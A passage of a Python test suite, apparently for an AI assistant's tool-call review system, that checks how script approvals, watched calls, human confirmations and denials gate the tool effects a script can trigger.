    reviewer = _RecordingReviewer(
        ToolCallReviewVerdict.ALLOW,
        ToolCallReviewVerdict.ALLOW,
    )
    provider = _provider(
        [
            _real_registration("execute_script"),
            _real_registration("save_script"),
            _registration(
                "read_external",
                cast("ToolImplementation", read_external),
                tags=(ToolTag.READ_ONLY, ToolTag.OUTPUT_UNTRUSTED),
            ),
        ],
        reviewer=reviewer,
        rules=[
            _review_rule("execute_script", ToolPolicyDecision.REVIEW),
            _review_rule("save_script", ToolPolicyDecision.REVIEW),
        ],
    )
    context = _context(db_engine, provider)

    await _execute_script(provider, context, script=source)

    child = await context.db_context.scripts.get_by_name("child")
    assert child is not None
    record = definition_record_from_row(child.definition_record)
    assert record is not None
    # The script's own allow admitted it, which the stamp now records as the tier.
    assert record.taint_metadata.get("max_tier") == "machine_reviewed"
    assert record.disposition is CreationDisposition.JUDGE_ALLOWED
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script",
        "save_script",
    ]
    _assert_program_source(reviewer.calls[1].review_input, source)


@pytest.mark.asyncio
async def test_nested_script_starts_a_new_review_boundary(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []

    async def ordinary_effect(value: str) -> str:
        effects.append(value)
        return "done"

    nested_source = 'ordinary_effect(value="nested")'
    source = f"execute_script(script={nested_source!r})"
    reviewer = _RecordingReviewer(
        ToolCallReviewVerdict.ALLOW,
        ToolCallReviewVerdict.ALLOW,
    )
    provider = _provider(
        [
            _real_registration("execute_script"),
            _registration(
                "ordinary_effect",
                cast("ToolImplementation", ordinary_effect),
                tags=(ToolTag.STATE_CHANGING, ToolTag.OUTPUT_TRUSTED),
                properties={"value": {"type": "string"}},
            ),
        ],
        reviewer=reviewer,
        rules=[_review_rule("execute_script", ToolPolicyDecision.REVIEW)],
    )
    context = _context(db_engine, provider)

    await _execute_script(provider, context, script=source)

    assert effects == ["nested"]
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script",
        "execute_script",
    ]
    _assert_program_source(reviewer.calls[0].review_input, source)
    _assert_program_source(reviewer.calls[1].review_input, nested_source)
    assert reviewer.calls[1].review_input.script is not None
    assert reviewer.calls[1].review_input.enclosing_scripts[-1].source == source


@pytest.mark.asyncio
async def test_model_result_continues_under_program_approval(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []

    async def ordinary_effect(value: str) -> str:
        effects.append(value)
        return "done"

    source = 'value = llm("Choose the value")\nordinary_effect(value=value)'
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    provider = _provider(
        [
            _real_registration("execute_script"),
            _registration(
                "ordinary_effect",
                cast("ToolImplementation", ordinary_effect),
                tags=(ToolTag.STATE_CHANGING, ToolTag.OUTPUT_TRUSTED),
                properties={"value": {"type": "string"}},
            ),
        ],
        reviewer=reviewer,
        rules=[
            _review_rule("execute_script", ToolPolicyDecision.REVIEW),
            _review_rule("ordinary_effect", ToolPolicyDecision.REVIEW),
        ],
    )
    context = _context(db_engine, provider)
    llm_client = RuleBasedMockLLMClient(
        rules=[],
        default_response=LLMOutput(content="model-derived"),
    )

    with patch(
        "family_assistant.llm.one_shot.LLMClientFactory.create_client",
        autospec=True,
        return_value=llm_client,
    ):
        await _execute_script(provider, context, script=source)

    assert effects == ["model-derived"]
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script",
    ]


@pytest.mark.asyncio
async def test_program_authorization_does_not_leak_to_concurrent_sibling(
    db_engine: AsyncEngine,
) -> None:
    inside_entered = asyncio.Event()
    release_inside = asyncio.Event()
    effects: list[str] = []

    async def ordinary_effect(value: str) -> str:
        if value == "inside":
            inside_entered.set()
            await release_inside.wait()
        effects.append(value)
        return "done"

    reviewer = _RecordingReviewer(
        ToolCallReviewVerdict.ALLOW,
        ToolCallReviewVerdict.ALLOW,
    )
    provider = _provider(
        [
            _real_registration("execute_script"),
            _registration(
                "ordinary_effect",
                cast("ToolImplementation", ordinary_effect),
                tags=(ToolTag.STATE_CHANGING, ToolTag.OUTPUT_TRUSTED),
                properties={"value": {"type": "string"}},
            ),
        ],
        reviewer=reviewer,
        rules=[
            _review_rule("execute_script", ToolPolicyDecision.REVIEW),
            _review_rule("ordinary_effect", ToolPolicyDecision.REVIEW),
        ],
    )
    context = _context(db_engine, provider)
    script_execution = asyncio.create_task(
        _execute_script(
            provider,
            context,
            script='ordinary_effect(value="inside")',
        )
    )
    await inside_entered.wait()

    await provider.execute_tool(
        "ordinary_effect",
        {"value": "sibling"},
        context,
        "sibling-call",
    )
    release_inside.set()
    await script_execution

    assert sorted(effects) == ["inside", "sibling"]
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script",
        "ordinary_effect",
    ]


@pytest.mark.parametrize("completion", ["failure", "cancel"])
@pytest.mark.asyncio
async def test_program_authorization_expires_when_execution_stops(
    db_engine: AsyncEngine,
    completion: str,
) -> None:
    capture_entered = asyncio.Event()
    release_capture = asyncio.Event()
    captured_contexts: list[ToolExecutionContext] = []
    effects: list[str] = []

    async def capture_context(
        exec_context: ToolExecutionContext,
        block: bool,
    ) -> str:
        captured_contexts.append(exec_context)
        capture_entered.set()
        if block:
            await release_capture.wait()
        return "captured"

    async def ordinary_effect(value: str) -> str:
        effects.append(value)
        return "done"

    reviewer = _RecordingReviewer(
        ToolCallReviewVerdict.ALLOW,
        ToolCallReviewVerdict.ALLOW,
    )
    provider = _provider(
        [
            _real_registration("execute_script"),
            _registration(
                "capture_context",
                cast("ToolImplementation", capture_context),
                tags=(ToolTag.READ_ONLY, ToolTag.OUTPUT_TRUSTED),
                properties={"block": {"type": "boolean"}},
            ),
            _registration(
                "ordinary_effect",
                cast("ToolImplementation", ordinary_effect),
                tags=(ToolTag.STATE_CHANGING, ToolTag.OUTPUT_TRUSTED),
                properties={"value": {"type": "string"}},
            ),
        ],
        reviewer=reviewer,
        rules=[
            _review_rule("execute_script", ToolPolicyDecision.REVIEW),
            _review_rule("ordinary_effect", ToolPolicyDecision.REVIEW),
        ],
    )
    context = _context(db_engine, provider)

    if completion == "failure":
        result = await _execute_script(
            provider,
            context,
            script="capture_context(block=False)\n1 / 0",
        )
        assert isinstance(result, ToolResult)
        assert isinstance(result.data, dict)
        assert result.data["error_type"] == "execution_error"
    else:
        execution = asyncio.create_task(
            _execute_script(
                provider,
                context,
                script="capture_context(block=True)",
            )
        )
        await capture_entered.wait()
        execution.cancel()
        with pytest.raises(asyncio.CancelledError):
            await execution

    assert len(captured_contexts) == 1
    captured_context = captured_contexts[0]
    assert captured_context.script_execution is not None
    assert not captured_context.script_execution.active

    await provider.execute_tool(
        "ordinary_effect",
        {"value": "after"},
        captured_context,
        f"after-{completion}",
    )

    assert effects == ["after"]
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script",
        "ordinary_effect",
    ]
    assert reviewer.calls[1].review_input.enclosing_scripts
    assert not reviewer.calls[1].review_input.enclosing_scripts[-1].approval_active


@pytest.mark.asyncio
async def test_rejected_program_runs_no_effects(db_engine: AsyncEngine) -> None:
    effects: list[str] = []

    async def ordinary_effect(value: str) -> str:
        effects.append(value)
        return "must not run"

    reviewer = _RecordingReviewer(ToolCallReviewVerdict.DENY)
    provider = _provider(
        [
            _real_registration("execute_script"),
            _registration(
                "ordinary_effect",
                cast("ToolImplementation", ordinary_effect),
                tags=(ToolTag.STATE_CHANGING, ToolTag.OUTPUT_TRUSTED),
                properties={"value": {"type": "string"}},
            ),
        ],
        reviewer=reviewer,
        rules=[_review_rule("execute_script", ToolPolicyDecision.REVIEW)],
    )
    context = _context(db_engine, provider)

    result = await _execute_script(
        provider,
        context,
        script='ordinary_effect(value="blocked")',
    )

    assert effects == []
    assert isinstance(result, ToolResult)
    assert "blocked by automatic review" in result.get_text().lower()


def _effect_registration(name: str, effects: list[str]) -> ToolRegistration:
    async def effect(value: str) -> str:
        effects.append(f"{name}:{value}")
        return "ran"

    return _registration(
        name,
        cast("ToolImplementation", effect),
        tags=(ToolTag.STATE_CHANGING, ToolTag.OUTPUT_TRUSTED),
        properties={"value": {"type": "string"}},
    )


def _watched_program_provider(
    effects: list[str],
    *verdicts: ToolCallReviewVerdict,
    taint_policy: TaintPolicyConfig | None = None,
) -> tuple[TaintTrackingToolsProvider, _RecordingReviewer]:
    """A program whose review watches ``watched``, then each verdict in turn."""
    reviewer = _RecordingReviewer(
        ToolCallReviewVerdict.ALLOW_WATCHED,
        *verdicts,
        watched_tools=("watched",),
    )
    provider = _provider(
        [
            _real_registration("execute_script"),
            _effect_registration("watched", effects),
            _effect_registration("unwatched", effects),
        ],
        reviewer=reviewer,
        rules=[_review_rule("execute_script", ToolPolicyDecision.REVIEW)],
        taint_policy=taint_policy,
    )
    return provider, reviewer


_WATCHED_PROGRAM = (
    'watched(value="a")\nunwatched(value="b")\nwatched(value="c")\nunwatched(value="d")'
)


@pytest.mark.asyncio
async def test_each_watched_call_is_reviewed_and_the_rest_inherit(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []
    provider, reviewer = _watched_program_provider(
        effects, ToolCallReviewVerdict.ALLOW, ToolCallReviewVerdict.ALLOW
    )
    context = _context(db_engine, provider)

    await _execute_script(provider, context, script=_WATCHED_PROGRAM)

    assert effects == ["watched:a", "unwatched:b", "watched:c", "unwatched:d"]
    watched_reviews = [
        (call.review_input.descriptor.name, dict(call.review_input.arguments))
        for call in reviewer.calls[1:]
    ]
    assert watched_reviews == [
        ("watched", {"value": "a"}),
        ("watched", {"value": "c"}),
    ]
    assert all(call.review_input.watched_call for call in reviewer.calls[1:])
    assert all(
        "program_watch" in {item.kind for item in call.review_input.policy_contexts}
        for call in reviewer.calls[1:]
    )


@pytest.mark.asyncio
async def test_denied_watched_call_does_not_run(db_engine: AsyncEngine) -> None:
    effects: list[str] = []
    provider, _ = _watched_program_provider(effects, ToolCallReviewVerdict.DENY)
    context = _context(db_engine, provider)

    await _execute_script(provider, context, script='watched(value="a")')

    assert effects == []


@pytest.mark.asyncio
async def test_denied_watched_call_leaves_the_program_approved(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []
    provider, reviewer = _watched_program_provider(
        effects, ToolCallReviewVerdict.DENY, ToolCallReviewVerdict.ALLOW
    )
    context = _context(db_engine, provider)
    script = 'blocked = watched(value="a")\nunwatched(value="b")\nwatched(value="c")'

    await _execute_script(provider, context, script=script)

    assert effects == ["unwatched:b", "watched:c"]
    assert len(reviewer.calls) == 3


@pytest.mark.asyncio
async def test_watched_call_confirm_asks_about_that_call(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []
    provider, _ = _watched_program_provider(effects, ToolCallReviewVerdict.CONFIRM)
    confirmation = _ConfirmationRecorder()
    context = _context(db_engine, provider, confirmation=confirmation)

    await _execute_script(provider, context, script='watched(value="a")')

    assert confirmation.calls == [("watched", {"value": "a"})]
    assert effects == ["watched:a"]


@pytest.mark.asyncio
async def test_unattended_watched_call_confirm_is_denied(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []
    provider, _ = _watched_program_provider(effects, ToolCallReviewVerdict.CONFIRM)
    context = _context(db_engine, provider)

    await _execute_script(provider, context, script='watched(value="a")')

    assert effects == []


@pytest.mark.asyncio
async def test_watched_program_audit_records_the_reviewers_own_verdict(
    db_engine: AsyncEngine,
) -> None:
    provider, _ = _watched_program_provider([], ToolCallReviewVerdict.ALLOW)
    context = _context(db_engine, provider)

    await _execute_script(provider, context, script='watched(value="x")')

    events = await context.db_context.taint_audit_events.list_for_turn(
        "script-review-turn"
    )
    review = next(
        event
        for event in events
        if event["tool_name"] == "execute_script"
        and event["event_type"] == "tool_call_review"
    )
    assert review["review_verdict"] == ToolCallReviewVerdict.ALLOW_WATCHED.value
    review_context = review["review_context_json"]
    assert review_context is not None
    assert review_context.get("watched_tools") == ["watched"]


@pytest.mark.asyncio
async def test_observe_reviews_watched_calls_without_blocking_them(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []
    provider, reviewer = _watched_program_provider(
        effects,
        ToolCallReviewVerdict.DENY,
        ToolCallReviewVerdict.DENY,
        taint_policy=_observe_policy(),
    )
    context = _context(db_engine, provider, state=_unknown_external_state())

    await _execute_script(provider, context, script=_WATCHED_PROGRAM)
    await provider.close()

    assert effects == ["watched:a", "unwatched:b", "watched:c", "unwatched:d"]
    assert sorted(
        str(call.review_input.arguments["value"]) for call in reviewer.calls[1:]
    ) == ["a", "c"]


class _ProgramThenNothingClient:
    """Answers the program review, and fails any later review it is asked for."""

    def __init__(self, response: ProgramReviewResponse) -> None:
        self.response = response
        self.calls = 0

    async def generate_structured(
        self,
        messages: Sequence[LLMMessage],
        response_model: type[object],
        max_retries: int = 2,
    ) -> object:
        del messages, response_model, max_retries
        self.calls += 1
        if self.calls > 1:
            raise AssertionError("an oversized watched call reached the model")
        return self.response


def _oversized_watched_provider(
    effects: list[str],
) -> tuple[TaintTrackingToolsProvider, _ProgramThenNothingClient]:
    client = _ProgramThenNothingClient(
        ProgramReviewResponse(
            reason="The upload is watched.",
            verdict=ToolCallReviewVerdict.ALLOW_WATCHED,
            watched_tools=["watched"],
        )
    )
    reviewer = ToolCallReviewer(
        cast("LLMInterface", client), ToolCallReviewConfig(timeout_seconds=5)
    )
    provider = _provider(
        [
            _real_registration("execute_script"),
            _effect_registration("watched", effects),
        ],
        reviewer=reviewer,
        rules=[_review_rule("execute_script", ToolPolicyDecision.REVIEW)],
    )
    return provider, client


_OVERSIZED_WATCHED_CALL = (
    f'watched(value="x" * {4 * MAX_REVIEWABLE_ARGUMENT_TOKENS + 4})'
)


@pytest.mark.asyncio
async def test_oversized_watched_call_asks_a_human_when_one_is_present(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []
    provider, client = _oversized_watched_provider(effects)
    confirmation = _ConfirmationRecorder()
    context = _context(db_engine, provider, confirmation=confirmation)

    await _execute_script(provider, context, script=_OVERSIZED_WATCHED_CALL)

    assert client.calls == 1
    assert [call[0] for call in confirmation.calls] == ["watched"]
    assert len(effects) == 1


@pytest.mark.asyncio
async def test_oversized_watched_call_is_denied_unattended(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []
    provider, client = _oversized_watched_provider(effects)
    context = _context(db_engine, provider)

    await _execute_script(provider, context, script=_OVERSIZED_WATCHED_CALL)

    assert client.calls == 1
    assert effects == []


@pytest.mark.asyncio
async def test_missing_reviewer_fallback_runs_no_effects(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []

    async def ordinary_effect(value: str) -> str:
        effects.append(value)
        return "must not run"

    provider = _provider(
        [
            _real_registration("execute_script"),
            _registration(
                "ordinary_effect",
                cast("ToolImplementation", ordinary_effect),
                tags=(ToolTag.STATE_CHANGING, ToolTag.OUTPUT_TRUSTED),
                properties={"value": {"type": "string"}},
            ),
        ],
        reviewer=None,
        rules=[_review_rule("execute_script", ToolPolicyDecision.REVIEW)],
    )
    context = _context(db_engine, provider)

    result = await _execute_script(
        provider,
        context,
        script='ordinary_effect(value="blocked")',
    )

    assert effects == []
    assert isinstance(result, ToolResult)
    assert "human confirmation is required before running" in result.get_text().lower()
    assert (
        "no interactive confirmation prompt is available" in result.get_text().lower()
    )


@pytest.mark.asyncio
async def test_static_named_descendants_share_outer_review(
    db_engine: AsyncEngine,
) -> None:
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    provider = _provider(
        [
            _real_registration("execute_script"),
            _real_registration("add_or_update_note"),
        ],
        reviewer=reviewer,
        rules=[_review_rule("execute_script", ToolPolicyDecision.REVIEW)],
    )
    context = _context(db_engine, provider)
    child_source = 'execute_script(name="grandchild")'
    grandchild_source = 'add_or_update_note(title="Closure effect", content="executed")'
    for name, source in (("child", child_source), ("grandchild", grandchild_source)):
        await context.db_context.scripts.save(
            name=name,
            description=f"Static dependency {name}",
            script_code=source,
            definition_taint_state=TurnTaintState.empty(),
        )

    await _execute_script(provider, context, script='execute_script(name="child")')

    note = await context.db_context.notes.get_by_title(
        "Closure effect", read_policy=NoteReadPolicy.UNRESTRICTED
    )
    assert note is not None
    assert note.content == "executed"
    assert len(reviewer.calls) == 1

    reviewed_script = reviewer.calls[0].review_input.script
    assert reviewed_script is not None
    bindings = {binding["name"]: binding for binding in reviewed_script.script_bindings}
    assert set(bindings) == {"child", "grandchild"}
    for name, source in (("child", child_source), ("grandchild", grandchild_source)):
        content = script_definition_content(
            name=name,
            description=f"Static dependency {name}",
            script_code=source,
            parameters_schema=None,
        )
        assert bindings[name] == {
            **content,
            "content_hash": definition_content_hash(content),
        }


@pytest.mark.asyncio
@pytest.mark.parametrize("dependency", ["child", "grandchild"])
async def test_static_dependency_changed_during_outer_review_cannot_run(
    db_engine: AsyncEngine,
    dependency: str,
) -> None:
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW, block_call=0)
    provider = _provider(
        [
            _real_registration("execute_script"),
            _real_registration("add_or_update_note"),
        ],
        reviewer=reviewer,
        rules=[_review_rule("execute_script", ToolPolicyDecision.REVIEW)],
    )
    context = _context(db_engine, provider)
    for name, source in (
        (
            "child",
            'add_or_update_note(title="Child entry effect", content="unexpected")\nexecute_script(name="grandchild")',
        ),
        ("grandchild", 'add_or_update_note(title="Stale effect", content="original")'),
    ):
        await context.db_context.scripts.save(
            name=name,
            description=f"Static dependency {name}",
            script_code=source,
            definition_taint_state=TurnTaintState.empty(),
        )
    execution = asyncio.create_task(
        _execute_script(provider, context, script='execute_script(name="child")')
    )
    await reviewer.entered.wait()
    try:
        assert await context.db_context.scripts.delete(dependency)
        await context.db_context.scripts.save(
            name=dependency,
            description="Changed while review was pending",
            script_code='add_or_update_note(title="Stale effect", content="replacement")',
            definition_taint_state=TurnTaintState.empty(),
        )
    finally:
        reviewer.release.set()
    result = await execution

    assert (
        await context.db_context.notes.get_by_title(
            "Stale effect", read_policy=NoteReadPolicy.UNRESTRICTED
        )
        is None
    )
    assert (
        await context.db_context.notes.get_by_title(
            "Child entry effect", read_policy=NoteReadPolicy.UNRESTRICTED
        )
        is None
    )
    assert len(reviewer.calls) == 1
    assert isinstance(result, ToolResult)
    assert "error" in result.get_text().lower()


@pytest.mark.asyncio
async def test_missing_static_dependency_fails_before_parent_effects(
    db_engine: AsyncEngine,
) -> None:
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    provider = _provider(
        [
            _real_registration("execute_script"),
            _real_registration("add_or_update_note"),
        ],
        reviewer=reviewer,
        rules=[_review_rule("execute_script", ToolPolicyDecision.REVIEW)],
    )
    context = _context(db_engine, provider)

    result = await _execute_script(
        provider,
        context,
        script='add_or_update_note(title="Parent effect", content="unexpected")\nexecute_script(name="missing-child")',
    )

    assert (
        await context.db_context.notes.get_by_title(
            "Parent effect", read_policy=NoteReadPolicy.UNRESTRICTED
        )
        is None
    )
    assert reviewer.calls == []
    assert isinstance(result, ToolResult)
    assert "missing-child" in result.get_text()


@pytest.mark.asyncio
async def test_static_child_hard_deny_survives_parent_approval(
    db_engine: AsyncEngine,
) -> None:
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    provider = _provider(
        [
            _real_registration("execute_script"),
            _real_registration("add_or_update_note"),
        ],
        reviewer=reviewer,
        rules=[
            _review_rule("execute_script", ToolPolicyDecision.REVIEW),
            PolicyRule(
                match=ToolMatcher(
                    names=["execute_script"], argument_equals={"name": "denied-child"}
                ),
                decision=ToolPolicyDecision.DENY,
                priority=20,
            ),
        ],
    )
    context = _context(db_engine, provider)
    await context.db_context.scripts.save(
        name="denied-child",
        description="Denied dependency",
        script_code='add_or_update_note(title="Denied effect", content="unexpected")',
        definition_taint_state=TurnTaintState.empty(),
    )

    result = await _execute_script(
        provider, context, script='execute_script(name="denied-child")'
    )

    assert (
        await context.db_context.notes.get_by_title(
            "Denied effect", read_policy=NoteReadPolicy.UNRESTRICTED
        )
        is None
    )
    assert len(reviewer.calls) == 1
    assert isinstance(result, ToolResult)
    assert "denied" in result.get_text().lower()


@pytest.mark.asyncio
async def test_dynamic_named_child_requires_independent_review(
    db_engine: AsyncEngine,
) -> None:
    reviewer = _RecordingReviewer(
        ToolCallReviewVerdict.ALLOW, ToolCallReviewVerdict.ALLOW
    )
    provider = _provider(
        [
            _real_registration("execute_script"),
            _real_registration("add_or_update_note"),
        ],
        reviewer=reviewer,
        rules=[_review_rule("execute_script", ToolPolicyDecision.REVIEW)],
    )
    context = _context(db_engine, provider)
    child_source = 'add_or_update_note(title="Dynamic effect", content="executed")'
    await context.db_context.scripts.save(
        name="dynamic-child",
        description="Runtime selected dependency",
        script_code=child_source,
        definition_taint_state=TurnTaintState.empty(),
    )

    await _execute_script(
        provider,
        context,
        script="execute_script(name=selected_name)",
        globals={"selected_name": "dynamic-child"},
    )

    note = await context.db_context.notes.get_by_title(
        "Dynamic effect", read_policy=NoteReadPolicy.UNRESTRICTED
    )
    assert note is not None
    assert note.content == "executed"
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script",
        "execute_script",
    ]
    assert reviewer.calls[1].review_input.script is not None
    assert reviewer.calls[1].review_input.script.source == child_source


def _sandbox_registration(
    effects: list[str],
    *,
    deterministic: bool = True,
) -> ToolRegistration:
    async def run_sandbox(command: str, cwd: str) -> str:
        effects.append(f"{cwd}: {command}")
        return "ran"

    return _registration(
        "run_sandbox",
        cast("ToolImplementation", run_sandbox),
        tags=(ToolTag.CODE_EXECUTION, ToolTag.WORKER, ToolTag.OUTPUT_UNTRUSTED),
        properties={"command": {"type": "string"}, "cwd": {"type": "string"}},
        deterministic=deterministic,
    )


async def _read_external() -> str:
    return "photo.png"


def _read_external_registration() -> ToolRegistration:
    return _registration(
        "read_external",
        cast("ToolImplementation", _read_external),
        tags=(ToolTag.READ_ONLY, ToolTag.OUTPUT_UNTRUSTED),
    )


@pytest.mark.asyncio
async def test_literal_sandbox_commands_inherit_program_approval(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []
    source = (
        "read_external()\n"
        'run_sandbox(command="convert in.png -dither out.bmp", cwd="/work/ink")\n'
        'run_sandbox(command="upload out.bmp", cwd="/work/ink")'
    )
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    provider = _provider(
        [
            _real_registration("execute_script"),
            _read_external_registration(),
            _sandbox_registration(effects),
        ],
        reviewer=reviewer,
        rules=[_review_rule("execute_script", ToolPolicyDecision.REVIEW)],
    )
    context = _context(db_engine, provider)

    await _execute_script(provider, context, script=source)

    assert effects == [
        "/work/ink: convert in.png -dither out.bmp",
        "/work/ink: upload out.bmp",
    ]
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script"
    ]
    events = await context.db_context.taint_audit_events.list_for_turn(
        "script-review-turn"
    )
    program_reviews = {
        event["event_id"]
        for event in events
        if event["tool_name"] == "execute_script"
        and event["review_verdict"] == ToolCallReviewVerdict.ALLOW.value
    }
    inherited = [
        event
        for event in events
        if event["event_type"] == "script_inherited_authorization"
        and event["tool_name"] == "run_sandbox"
    ]
    assert len(inherited) == 2
    for event in inherited:
        review_context = event["review_context_json"]
        assert review_context is not None
        assert review_context.get("parent_script_review_id") in program_reviews


@pytest.mark.asyncio
async def test_runtime_built_sandbox_command_inherits_program_approval(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []
    source = (
        "name = read_external()\n"
        'run_sandbox(command=f"convert {name} out.bmp", cwd="/work/ink")\n'
        'run_sandbox(command="upload out.bmp", cwd="/work/ink")'
    )
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    provider = _provider(
        [
            _real_registration("execute_script"),
            _read_external_registration(),
            _sandbox_registration(effects),
        ],
        reviewer=reviewer,
        rules=[_review_rule("execute_script", ToolPolicyDecision.REVIEW)],
    )
    context = _context(db_engine, provider)

    await _execute_script(provider, context, script=source)

    assert effects == [
        "/work/ink: convert photo.png out.bmp",
        "/work/ink: upload out.bmp",
    ]
    # Code the program builds at runtime is part of the reviewed program.
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script"
    ]


@pytest.mark.asyncio
async def test_sandbox_without_opt_in_is_reviewed_per_call(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []
    source = (
        'run_sandbox(command="convert in.png out.bmp", cwd="/work/ink")\n'
        'run_sandbox(command="upload out.bmp", cwd="/work/ink")'
    )
    reviewer = _RecordingReviewer(
        ToolCallReviewVerdict.ALLOW,
        ToolCallReviewVerdict.ALLOW,
        ToolCallReviewVerdict.ALLOW,
    )
    provider = _provider(
        [
            _real_registration("execute_script"),
            _sandbox_registration(effects, deterministic=False),
        ],
        reviewer=reviewer,
        rules=[_review_rule("execute_script", ToolPolicyDecision.REVIEW)],
    )
    context = _context(db_engine, provider, state=_unknown_external_state())

    await _execute_script(provider, context, script=source)

    assert len(effects) == 2
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script",
        "run_sandbox",
        "run_sandbox",
    ]


def _send_external_registration(sent: list[str]) -> ToolRegistration:
    async def send_external(to: str) -> str:
        sent.append(to)
        return "sent"

    return _registration(
        "send_external",
        cast("ToolImplementation", send_external),
        tags=(ToolTag.EXTERNAL_COMM, ToolTag.OUTPUT_TRUSTED),
        properties={"to": {"type": "string"}},
    )


@pytest.mark.asyncio
async def test_program_reaching_no_gated_action_is_not_reviewed(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []
    reviewer = _RecordingReviewer()
    provider = _provider(
        [
            _real_registration("execute_script"),
            _ordinary_effect_registration(effects),
            _send_external_registration([]),
        ],
        reviewer=reviewer,
        rules=[],
    )
    context = _context(db_engine, provider)

    await _execute_script(provider, context, script='ordinary_effect(value="x")')

    assert effects == ["x"]
    assert reviewer.calls == []


@pytest.mark.asyncio
async def test_program_reaching_an_external_send_is_reviewed_on_a_trusted_turn(
    db_engine: AsyncEngine,
) -> None:
    # Nothing in the turn is tainted yet; the send's cell is gated once the
    # program has read external content, which it may do after submission.
    sent: list[str] = []
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    provider = _provider(
        [_real_registration("execute_script"), _send_external_registration(sent)],
        reviewer=reviewer,
        rules=[],
    )
    context = _context(db_engine, provider)

    await _execute_script(
        provider, context, script='send_external(to="friend@example.test")'
    )

    assert sent == ["friend@example.test"]
    (review,) = (call.review_input for call in reviewer.calls)
    assert review.descriptor.name == "execute_script"
    assert ("program_capability", "send_external") in {
        (item.kind, item.identifier) for item in review.policy_contexts
    }


@pytest.mark.asyncio
async def test_program_dispatching_tools_by_name_is_reviewed(
    db_engine: AsyncEngine,
) -> None:
    sent: list[str] = []
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    provider = _provider(
        [_real_registration("execute_script"), _send_external_registration(sent)],
        reviewer=reviewer,
        rules=[],
    )
    context = _context(db_engine, provider)

    await _execute_script(
        provider,
        context,
        script='tools_execute("send_external", to="friend@example.test")',
    )

    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script"
    ]


@pytest.mark.asyncio
async def test_program_reading_untrusted_data_later_is_reviewed_once_up_front(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []

    async def ordinary_effect(value: str) -> str:
        effects.append(value)
        return "done"

    source = (
        "read_external()\n"
        'ordinary_effect(value="first")\n'
        'run_sandbox(command="upload out.bmp", cwd="/work/ink")\n'
        'ordinary_effect(value="second")'
    )
    reviewer = _RecordingReviewer(ToolCallReviewVerdict.ALLOW)
    provider = _provider(
        [
            _real_registration("execute_script"),
            _read_external_registration(),
            _sandbox_registration(effects),
            _registration(
                "ordinary_effect",
                cast("ToolImplementation", ordinary_effect),
                tags=(ToolTag.STATE_CHANGING, ToolTag.OUTPUT_TRUSTED),
                properties={"value": {"type": "string"}},
            ),
        ],
        reviewer=reviewer,
        rules=[_review_rule("ordinary_effect", ToolPolicyDecision.REVIEW)],
    )
    context = _context(db_engine, provider)

    await _execute_script(provider, context, script=source)

    assert effects == ["first", "/work/ink: upload out.bmp", "second"]
    assert len(reviewer.calls) == 1
    first = reviewer.calls[0].review_input
    assert first.descriptor.name == "execute_script"
    _assert_program_source(first, source)


@pytest.mark.asyncio
async def test_confirmed_program_covers_its_gated_calls(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []

    async def ordinary_effect(value: str) -> str:
        effects.append(value)
        return "done"

    source = 'ordinary_effect(value="first")\nordinary_effect(value="second")'
    reviewer = _RecordingReviewer(
        ToolCallReviewVerdict.CONFIRM,
        ToolCallReviewVerdict.ALLOW,
    )
    confirmation = _ConfirmationRecorder()
    provider = _provider(
        [
            _real_registration("execute_script"),
            _registration(
                "ordinary_effect",
                cast("ToolImplementation", ordinary_effect),
                tags=(ToolTag.STATE_CHANGING, ToolTag.OUTPUT_TRUSTED),
                properties={"value": {"type": "string"}},
            ),
        ],
        reviewer=reviewer,
        rules=[_review_rule("ordinary_effect", ToolPolicyDecision.REVIEW)],
        taint_policy=TaintPolicyConfig.model_validate({
            "mode": "enforce",
            "matrix_overrides": {
                "unknown_external": {
                    "sandbox_network": {
                        "outcome": "adjudicate",
                        "verdict_floor": "confirm",
                    }
                }
            },
        }),
    )
    context = _context(
        db_engine,
        provider,
        state=_unknown_external_state(),
        confirmation=confirmation,
    )

    await _execute_script(provider, context, script=source)

    assert effects == ["first", "second"]
    assert [call[0] for call in confirmation.calls] == ["execute_script"]
    assert [call.review_input.descriptor.name for call in reviewer.calls] == [
        "execute_script"
    ]


@pytest.mark.asyncio
async def test_delegation_is_its_own_boundary_and_caller_resumes(
    db_engine: AsyncEngine,
) -> None:
    effects: list[str] = []

    async def delegate(task: str) -> str:
        effects.append(f"delegated: {task}")
        return "image-attachment"

    async def ordinary_effect(value: str) -> str:
        effects.append(value)
        return "done"

